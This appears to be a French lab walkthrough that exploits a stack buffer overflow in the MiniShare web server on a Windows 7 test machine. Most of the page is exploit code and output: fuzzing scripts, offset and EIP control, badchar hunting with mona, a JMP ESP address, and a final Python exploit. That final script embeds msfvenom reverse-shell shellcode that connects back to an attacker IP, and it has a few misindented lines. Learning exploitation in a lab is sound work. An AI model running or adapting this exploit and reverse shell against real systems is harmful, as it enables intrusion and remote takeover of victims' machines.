---
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# MiniShare

<details>

<summary>Installation de l'environnement Buffer Overflow</summary>

1. Téléchargez la machine [Windows 7 Basic 32 bits](https://lecrabeinfo.net/telecharger/windows-7-edition-familiale-basique-sp1-x86) :
2. À l'intérieur de la machine, téléchargez le [debugger ](https://www.immunityinc.com/products/debugger/):
3. Une fois installé, exécutez la commande suivante dans le terminal :

```bash
bcdedit.exe /set {current} nx AlwaysOff
```

4. Copiez ce [script ](https://www.immunityinc.com/products/debugger/)dans un fichier .py :
5. Collez le script dans `c:\Program Files\Immunity Inc\Immunity Debugger\PyCommands`
6. Finalement on devra installer [MiniShare](https://sourceforge.net/projects/minishare/files/latest/download)

![](<../../../.gitbook/assets/Pasted image 20231220232456.png>)

</details>

*   Dans le débogueur d'immunité, nous attachons le mini partage :

    <br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231220232606.png" alt="" width="563"><figcaption></figcaption></figure>
* Nous allons maintenant procéder au fuzzing pour trouver le nombre d'octets :

```python
#!/usr/bin/python3
from struct import pack
import socket
import sys

ip_address = "192.168.71.139"
port = 80

def exploit():
    total_length = 100

    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(7)

            s.connect((ip_address, port))

            print("\n[+] Sending %d bytes" % total_length)

            s.send(b"GET " + b"\x41" * total_length + b" HTTP/1.1\r\n\r\n")
            s.recv(1024)
            s.close() 

            total_length += 100
        except:
            print("\n[!] The service seems to have crashed\n")
            print("\n[i] The service crashed with a total of %d bytes sent" % total_length)
            sys.exit(1)

if __name__ == '__main__':
    exploit()
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231220235400.png" alt="" width="563"><figcaption></figcaption></figure>

* Avec la commande suivante, nous créons 1800 octets :

```
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 1800
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221190602.png" alt=""><figcaption></figcaption></figure>

* Nous mettons à jour le script comme suit :

```python
#!/usr/bin/python3
from struct import pack
import socket
import sys

ip_address = "192.168.71.139"
port = 80

payload = b'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3A
f4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al
2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0
Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8A
w9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc
7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5
Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo1Bo2Bo3B
o4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu
2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0
Ca1Ca2Ca3Ca4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5Ce6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8C
f9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9'

def exploit():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(7)

        s.connect((ip_address, port))    

        s.send(b"GET " + payload + b" HTTP/1.1\r\n\r\n")
        s.recv(1024)
        s.close() 

    except:
        print("\n[!] The service seems to have crashed\n")
        sys.exit(1)

if __name__ == '__main__':
    exploit()
```

\
\- Nous devons copier l'EIP:

<figure><img src="../../../.gitbook/assets/Pasted image 20231221191506.png" alt="" width="563"><figcaption></figcaption></figure>

* Nous le collons dans le script en ajoutant 0x au début:

```
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 0x36684335
```

*   Il nous indique que cela correspond à 1787 :<br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231221191750.png" alt=""><figcaption></figcaption></figure>
* Voyons maintenant si nous avons la capacité de contrôler l'EIP :<br>

```python
#!/usr/bin/python3

from struct import pack
import socket
import sys

ip_address = "192.168.71.139"
port = 80

offset = 1787 

before_eip = b"A"*offset
eip = b"B"*4

payload = before_eip + eip 

def exploit():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(7)

        s.connect((ip_address, port))
 
        s.send(b"GET " + payload + b" HTTP/1.1\r\n\r\n")
        s.recv(1024)
        s.close() 

    except:
        print("\n[!] The service seems to have crashed\n")
        sys.exit(1)

if __name__ == '__main__':
    exploit()
```

* Effectivement on réussi à controler l'EIP:

<figure><img src="../../../.gitbook/assets/Pasted image 20231221192457.png" alt="" width="563"><figcaption></figcaption></figure>

* Maintenant nous devons trouver les Badchars:

```python
#!/usr/bin/python3

from struct import pack
import socket
import sys

ip_address = "192.168.71.139"
port = 80

offset = 1787 

before_eip = b"A"*offset
eip = b"B"*4

payload = before_eip + eip + b"C"*500 

def exploit():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(7)

        s.connect((ip_address, port))

        s.send(b"GET " + payload + b" HTTP/1.1\r\n\r\n")
        s.recv(1024)
        s.close() 

    except:
        print("\n[!] The service seems to have crashed\n")
        sys.exit(1)

if __name__ == '__main__':
    exploit()
```

*   Nous effectuons un suivi en "dump" du système ESP.

    <br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231221193020.png" alt="" width="563"><figcaption></figcaption></figure>
* Avec cette commande, nous créons le fichier bytearray :

```
!mona bytearray -cpb '\x00'
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221193225.png" alt=""><figcaption></figcaption></figure>

* À partir de ma machine d'attaquant, nous créons un serveur SMB pour nous transférer le fichier :

```bash
impacket-smbserver smbFolder $(pwd) -smb2support
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221193355.png" alt=""><figcaption></figcaption></figure>

*   Nous le transférons :

    <figure><img src="../../../.gitbook/assets/Pasted image 20231221193535.png" alt=""><figcaption></figcaption></figure>
*   Voici le nouveau script :

    ```python
    #!/usr/bin/python3

    from struct import pack
    import socket
    import sys

    ip_address = "192.168.71.139"
    port = 80

    offset = 1787 

    before_eip = b"A"*offset
    eip = b"B"*4

    badchars = (b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
    b"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
    b"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
    b"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
    b"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
    b"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
    b"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
    b"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff")

    payload = before_eip + eip + badchars

    def exploit():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(7)

            s.connect((ip_address, port))
         
            s.send(b"GET " + payload + b" HTTP/1.1\r\n\r\n")
            s.recv(1024)
            s.close() 

        except:
            print("\n[!] The service seems to have crashed\n")
            sys.exit(1)

    if __name__ == '__main__':
        exploit()
    ```
* Nous réenvoyons le contenu du système ESP au "dump" :

<figure><img src="../../../.gitbook/assets/Pasted image 20231221194132.png" alt=""><figcaption></figcaption></figure>

* Nous effectuons la comparaison :

```
!mona compare -a 0x03C238D0 -f C:\Users\jordan\Desktop\Analysis\bytearray.bin
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221194335.png" alt="" width="563"><figcaption></figcaption></figure>

* Nous écrasons le fichier sans les caractères indésirables et le retirons de notre script:

```bash
!mona bytearray -cpb '\x00\x0d'
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221194544.png" alt=""><figcaption></figcaption></figure>

*   Et si nous refaisons une comparaison, il n'y a plus de badchars :

    <figure><img src="../../../.gitbook/assets/Pasted image 20231221195044.png" alt=""><figcaption></figcaption></figure>
* Nous utilisons la commande `!mona modules`, nous prenons le "false".

<figure><img src="../../../.gitbook/assets/Pasted image 20231221225145.png" alt=""><figcaption></figcaption></figure>

* Si nous utilisons la commande suivante, dans ce cas, nous obtiendrons une erreur indiquant qu'il n'y a aucun pointeur existant :

```
!mona find -s '\xFF\xE4' -m minishare.exe
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221225723.png" alt=""><figcaption></figcaption></figure>

* Nous utilisons cette commande comme alternative et trouvons 44, puis sélectionnons un qui ne contient pas de caractères indésirables :

```
!mona findwild -s "JMP ESP"
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221225948.png" alt=""><figcaption></figcaption></figure>

* Nous le collons dans le script dans la variable EIP avec le préfixe "0x" et tout en minuscules :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231221230135.png" alt=""><figcaption></figcaption></figure></div>

* Maintenant, nous allons générer le code Shell pour faire la reverse shell :

```bash
msfvenom -p windows/shell_reverse_tcp --platform windows -a x86 LHOST=192.168.71.128 LPORT=443 -e x86/shikata_ga_nai EXITFUNC=thread -f c -b '\x00\x0d' 
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231221224519.png" alt="" width="563"><figcaption></figcaption></figure>

* Voici le nouveau script :

```python
#!/usr/bin/python3

from struct import pack
import socket
import sys

ip_address = "192.168.71.139"
port = 80

offset = 1787 

before_eip = b"A"*offset
eip = pack("<L", 0x7616be7f)

shellcode = (b"\xda\xd9\xd9\x74\x24\xf4\x58\x2b\xc9\xbf\xd3\xb2\xb4\xc4"
b"\xb1\x52\x83\xe8\xfc\x31\x78\x13\x03\xab\xa1\x56\x31\xb7"
b"\x2e\x14\xba\x47\xaf\x79\x32\xa2\x9e\xb9\x20\xa7\xb1\x09"
b"\x22\xe5\x3d\xe1\x66\x1d\xb5\x87\xae\x12\x7e\x2d\x89\x1d"
b"\x7f\x1e\xe9\x3c\x03\x5d\x3e\x9e\x3a\xae\x33\xdf\x7b\xd3"
b"\xbe\x8d\xd4\x9f\x6d\x21\x50\xd5\xad\xca\x2a\xfb\xb5\x2f"
b"\xfa\xfa\x94\xfe\x70\xa5\x36\x01\x54\xdd\x7e\x19\xb9\xd8"
b"\xc9\x92\x09\x96\xcb\x72\x40\x57\x67\xbb\x6c\xaa\x79\xfc"
b"\x4b\x55\x0c\xf4\xaf\xe8\x17\xc3\xd2\x36\x9d\xd7\x75\xbc"
b"\x05\x33\x87\x11\xd3\xb0\x8b\xde\x97\x9e\x8f\xe1\x74\x95"
b"\xb4\x6a\x7b\x79\x3d\x28\x58\x5d\x65\xea\xc1\xc4\xc3\x5d"
b"\xfd\x16\xac\x02\x5b\x5d\x41\x56\xd6\x3c\x0e\x9b\xdb\xbe"
b"\xce\xb3\x6c\xcd\xfc\x1c\xc7\x59\x4d\xd4\xc1\x9e\xb2\xcf"
b"\xb6\x30\x4d\xf0\xc6\x19\x8a\xa4\x96\x31\x3b\xc5\x7c\xc1"
b"\xc4\x10\xd2\x91\x6a\xcb\x93\x41\xcb\xbb\x7b\x8b\xc4\xe4"
b"\x9c\xb4\x0e\x8d\x37\x4f\xd9\x72\x6f\x08\x99\x1b\x72\x96"
b"\x98\x60\xfb\x70\xf0\x86\xaa\x2b\x6d\x3e\xf7\xa7\x0c\xbf"
b"\x2d\xc2\x0f\x4b\xc2\x33\xc1\xbc\xaf\x27\xb6\x4c\xfa\x15"
b"\x11\x52\xd0\x31\xfd\xc1\xbf\xc1\x88\xf9\x17\x96\xdd\xcc"
b"\x61\x72\xf0\x77\xd8\x60\x09\xe1\x23\x20\xd6\xd2\xaa\xa9"
b"\x9b\x6f\x89\xb9\x65\x6f\x95\xed\x39\x26\x43\x5b\xfc\x90"
b"\x25\x35\x56\x4e\xec\xd1\x2f\xbc\x2f\xa7\x2f\xe9\xd9\x47"
b"\x81\x44\x9c\x78\x2e\x01\x28\x01\x52\xb1\xd7\xd8\xd6\xd1"
b"\x35\xc8\x22\x7a\xe0\x99\x8e\xe7\x13\x74\xcc\x11\x90\x7c"
b"\xad\xe5\x88\xf5\xa8\xa2\x0e\xe6\xc0\xbb\xfa\x08\x76\xbb"
b"\x2e")

payload = before_eip + eip + b"\x90"*16 + shellcode

def exploit():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(7)
        s.connect((ip_address, port))
        s.send(b"GET " + payload + b" HTTP/1.1\r\n\r\n")
        s.recv(1024)
        s.close() 
 
     except:
         print("\n[!] The service seems to have crashed\n")
         sys.exit(1)
 
 if __name__ == '__main__':
     exploit()
```

* Nous écoutons avec rlwrap et obtenons enfin l'accès:

<figure><img src="../../../.gitbook/assets/Pasted image 20231221230651.png" alt=""><figcaption></figcaption></figure>
